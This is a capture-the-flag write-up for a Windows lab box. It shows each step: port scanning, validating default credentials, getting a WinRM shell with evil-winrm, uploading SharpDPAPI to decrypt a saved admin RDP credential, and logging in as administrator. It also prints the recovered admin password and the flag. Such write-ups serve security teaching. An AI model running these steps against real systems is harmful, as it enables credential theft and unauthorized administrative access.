# DPAPI — Windows Privilege Escalation CTF Writeup

**Target:** 172.31.1.190 (Hostname: `DPP`, Domain: `dpp`)
**Category:** Windows Escalation — Machine Control
**Difficulty:** Medium
**Flag:** `flag{iedahdu2AiphaaWaic0jioD0aetheeKa}`

## Summary

This box requires exploiting Windows' **Data Protection API (DPAPI)**, which encrypts sensitive
data (saved credentials, browser secrets, vault items) using a per-user master key derived from
the user's logon password. Once a low-privileged user's password is known, any DPAPI-protected
secrets belonging to that user — including saved credentials for other, more privileged accounts —
can be decrypted. The vulnerability here: a saved RDP credential for the **admin** account was
stored in the low-privileged `user` account's Credential Manager, protected only by `user`'s own
(weak, known) password.

## Recon

### Port scan
```bash
nmap -sC -sV 172.31.1.190
```
Key open ports:
| Port | Service |
|---|---|
| 135 | MSRPC |
| 139/445 | SMB |
| 3389 | RDP |
| 5985/5986 | WinRM |

### Credential validation
```bash
crackmapexec smb 172.31.1.190 -u 'user' -p 'user'
```
Result: `dpp\user:user` — valid low-privileged credentials (guessable default creds).

## Initial Access

Used the valid `user:user` credentials to get a PowerShell session over WinRM:
```bash
evil-winrm -i 172.31.1.190 -u user -p user
```

## Enumeration

```powershell
whoami /all
net user
dir C:\Users
```

Users on the box: `admin`, `Guest`, `DefaultAccount`, `techsupport`, `user`.

Found pre-existing enumeration artifacts (from an earlier winPEAS run) in `user`'s Documents
folder, including `winPEASx64.exe` and several `.txt` notes. Checked `techsupport`'s profile
(readable due to a permissions misconfiguration) and `user`'s own `AppData` — noticed a
**duplicated credential blob filename** present in both `user`'s and `techsupport`'s
`AppData\Local\Microsoft\Credentials\` folders:

```
DFBE70A7E5CC19A398EBF1B96859CE5D
```

This indicated a shared/copied DPAPI credential file worth decrypting.

Also checked `C:\Windows\Panther\Unattend.xml` for leftover sysprep credentials — dead end
(clean GCP deployment image, no embedded password).

## Exploitation — Decrypting DPAPI Credentials

Since `user`'s password (`user`) was already known, `user`'s DPAPI **master key** could be
derived directly, without needing to crack anything.

### Tooling

Used [SharpDPAPI](https://github.com/GhostPack/SharpDPAPI) (precompiled build pulled from
[Flangvik/SharpCollection](https://github.com/Flangvik/SharpCollection), since GhostPack does
not publish binaries):

```bash
wget "https://raw.githubusercontent.com/Flangvik/SharpCollection/master/NetFramework_4.7_x64/SharpDPAPI.exe" -O SharpDPAPI.exe
```

Uploaded via evil-winrm:
```
upload /path/to/SharpDPAPI.exe
```

### Decryption

```powershell
C:\Users\user\Documents\SharpDPAPI.exe credentials /password:user
```

This decrypted `user`'s master keys and used them to unlock the Credential Manager blobs,
revealing a saved RDP credential:

```
TargetName : Domain:target=TERMSRV/localhost
UserName   : admin
Credential : 3C|2Q4}I^G36^PL
```

## Privilege Escalation

Used the recovered `admin` credentials to open a new administrative session:

```bash
evil-winrm -i 172.31.1.190 -u admin -p '3C|2Q4}I^G36^PL'
```

Confirmed elevated access:
```powershell
whoami /all
```
Result: member of `BUILTIN\Administrators`, **High Mandatory Level**, full privilege set
(`SeDebugPrivilege`, `SeImpersonatePrivilege`, `SeBackupPrivilege`, etc.) — full local
administrator on `DPP`.

## Flag Capture

Flag was located under an alternate legacy path (`Documents and Settings`, a compatibility
symlink to the real profile directory) rather than the modern `C:\Users\admin\Desktop`:

```powershell
type "C:\Documents and Settings\admin\Documents\flag.txt"
```

```
flag{iedahdu2AiphaaWaic0jioD0aetheeKa}
```

## Key Takeaways

- **DPAPI security is only as strong as the user's logon password.** A weak or reused password
  (`user:user`) allowed full decryption of that user's protected credential store.
- **Credential Manager entries can leak lateral/vertical access paths.** A saved RDP credential
  for a privileged account, stored under a low-privileged user's DPAPI vault, effectively
  neutralizes the privilege boundary between the two accounts.
- **Misconfigured folder permissions** (readable `techsupport` profile) provided early hints
  about which DPAPI blobs were relevant/shared across accounts.
- Tools like `SharpDPAPI` (or `mimikatz`'s `dpapi::masterkey` / `dpapi::cred` modules) automate
  the master key → credential blob decryption chain once a user's password is known.

## Tools Used

- `nmap` — port/service enumeration
- `crackmapexec` — SMB credential validation
- `evil-winrm` — WinRM shell access
- `winPEAS` — pre-staged automated enumeration (found on target)
- `SharpDPAPI` — DPAPI master key & credential decryption
